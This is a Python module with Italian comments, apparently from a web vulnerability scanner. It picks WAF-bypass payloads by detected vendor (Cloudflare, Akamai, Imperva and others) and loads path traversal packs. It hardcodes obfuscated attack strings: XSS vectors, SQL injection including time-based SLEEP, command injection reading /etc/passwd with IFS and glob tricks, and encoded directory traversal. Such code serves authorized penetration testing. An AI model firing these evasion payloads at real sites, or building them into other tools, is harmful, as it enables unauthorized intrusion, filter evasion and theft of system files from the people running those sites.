"""Pack payload per la fusione (F5).

A) Payload per-vendor estratti da Awesome-WAF ('Known Bypasses') — offuscazioni
   d'attacco note contro WAF specifici. Quando il traceroute rileva il vendor del
   WAF, questi payload vengono iniettati nelle classi pertinenti del crawler.
B) Pack traversal LFI (ADVANCED-DIRECTORY-TRAVERSAL-PAYLOADS) — vendor-agnostico.

I payload sono SOLO candidati: la conferma resta ai motori context del crawler
(execution-confirmed). Fonti: github.com/0xInfection/Awesome-WAF,
github.com/.../ADVANCED-DIRECTORY-TRAVERSAL-PAYLOADS.
"""

from __future__ import annotations

import json
import logging
import os
from functools import lru_cache

logger = logging.getLogger(__name__)

_DATA = os.path.join(os.path.dirname(__file__), 'data')

# component rilevati dal traceroute → chiave vendor nel JSON Awesome-WAF.
_COMPONENT_TO_VENDOR = {
    'cloudflare': 'Cloudflare', 'cloudflare_waf': 'Cloudflare',
    'akamai': 'Kona SiteDefender', 'akamaighost': 'Kona SiteDefender',
    'kona': 'Kona SiteDefender', 'kona_sitedefender': 'Kona SiteDefender',
    'imperva': 'Imperva', 'incapsula': 'Imperva', 'imperva_incapsula': 'Imperva',
    'modsecurity': 'ModSecurity', 'mod_security': 'ModSecurity',
    'aws': 'AWS WAF', 'aws_waf': 'AWS WAF', 'awswaf': 'AWS WAF',
    'f5': 'F5 BIG-IP', 'f5_bigip': 'F5 BIG-IP', 'bigip': 'F5 BIG-IP',
    'big-ip': 'F5 BIG-IP', 'f5_asm': 'F5 ASM', 'asm': 'F5 ASM',
    'sucuri': 'Sucuri', 'wordfence': 'Wordfence',
    'barracuda': 'Barracuda', 'fortinet': 'Fortinet Fortiweb',
    'fortiweb': 'Fortinet Fortiweb', 'citrix': 'Citrix NetScaler',
    'netscaler': 'Citrix NetScaler', 'dotdefender': 'DotDefender',
    'webknight': 'WebKnight',
}

# classi del crawler servite dai pack vendor
_SUPPORTED_CLASSES = ('sqli', 'xss', 'rce', 'lfi')


@lru_cache(maxsize=1)
def _vendor_data() -> dict:
    try:
        with open(os.path.join(_DATA, 'waf_vendor_payloads.json'), encoding='utf-8') as f:
            return json.load(f)
    except Exception as e:  # pragma: no cover
        logger.debug(f"pack vendor non caricato: {e}")
        return {}


def map_waf_component_to_vendor(component):
    """component del traceroute (es. 'cloudflare_waf', 'AkamaiGHost') → chiave
    vendor del JSON, o None. Match esatto poi parziale."""
    if not component:
        return None
    key = str(component).strip().lower().replace(' ', '_').replace('-', '_')
    if key in _COMPONENT_TO_VENDOR:
        return _COMPONENT_TO_VENDOR[key]
    for frag, vendor in _COMPONENT_TO_VENDOR.items():
        if frag in key:
            return vendor
    return None


def vendor_payloads(component, vuln_class, limit: int = 15) -> list:
    """Payload noti anti-WAF per (vendor-del-component, classe). [] se
    vendor/classe sconosciuti. Nessun bucket 'generic': il dataset curato
    contiene solo payload iniettabili per classe (lo scaffolding HTTP e i PoC
    endpoint-specifici sono stati rimossi)."""
    vendor = map_waf_component_to_vendor(component)
    if not vendor or vuln_class not in _SUPPORTED_CLASSES:
        return []
    return list(_vendor_data().get(vendor, {}).get(vuln_class, []))[:limit]


@lru_cache(maxsize=1)
def _traversal_all() -> tuple:
    try:
        with open(os.path.join(_DATA, 'traversal_payloads.txt'), encoding='utf-8') as f:
            return tuple(l.strip() for l in f if l.strip() and not l.startswith('#'))
    except Exception as e:  # pragma: no cover
        logger.debug(f"pack traversal non caricato: {e}")
        return ()


def traversal_payloads(limit: int = 80) -> list:
    """Campione DIVERSIFICATO (a passo) del pack traversal LFI, cap a ``limit``,
    per coprire profondità/encoding vari senza esplodere le richieste."""
    allp = _traversal_all()
    if len(allp) <= limit:
        return list(allp)
    stride = max(1, len(allp) // limit)
    return list(allp[::stride])[:limit]


# Payload GENERICI cross-WAF (#61): offuscazioni ampiamente efficaci, NON
# vendor-specifiche. Fallback quando il traceroute rileva un WAF ma non c'è un
# pack vendor per quella classe (naxsi/azure_waf/paloalto/radware/sophos/...).
# Tecniche: comment-insertion, case-mix, encoding multiplo, equivalenze
# sintattiche, IFS/glob per RCE. Candidati: conferma ai motori context.
_GENERIC_WAF_PAYLOADS = {
    'xss': [
        "<svg/onload=alert(1)>",
        "<svg onload=alert&#40;1&#41;>",
        "<img src=x onerror=alert(1)>",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<details/open/ontoggle=alert(1)>",
        '"><svg/onload=confirm(1)>',
        "<a href=javascript:alert(1)>x</a>",
        "%3Csvg%2Fonload%3Dalert(1)%3E",
    ],
    'sqli': [
        "' OR '1'='1",
        "' OR 1=1-- -",
        "'/**/OR/**/1=1-- -",
        "' oR 1=1#",
        "'||1=1-- -",
        "1' AND SLEEP(5)-- -",
        "' UNION/**/SELECT/**/NULL-- -",
        "%27%20OR%201=1--%20-",
    ],
    'rce': [
        ";id",
        "|id",
        "$(id)",
        "`id`",
        ";cat /etc/passwd",
        ";c'a't /e't'c/pa's'swd",
        "/???/??t /???/??ss??",
        ";${IFS}cat${IFS}/etc/passwd",
    ],
    'lfi': [
        "../../../../../../etc/passwd",
        "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
        "....//....//....//....//etc/passwd",
        "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
        "/etc/passwd%00",
        "..%c0%af..%c0%af..%c0%afetc/passwd",
    ],
}


def generic_waf_payloads(vuln_class, limit: int = 12) -> list:
    """Offuscazioni GENERICHE cross-WAF per la classe. Fallback quando non c'è
    un pack vendor-specifico ma un WAF è presente. [] per classi non servite."""
    return list(_GENERIC_WAF_PAYLOADS.get(vuln_class, []))[:limit]
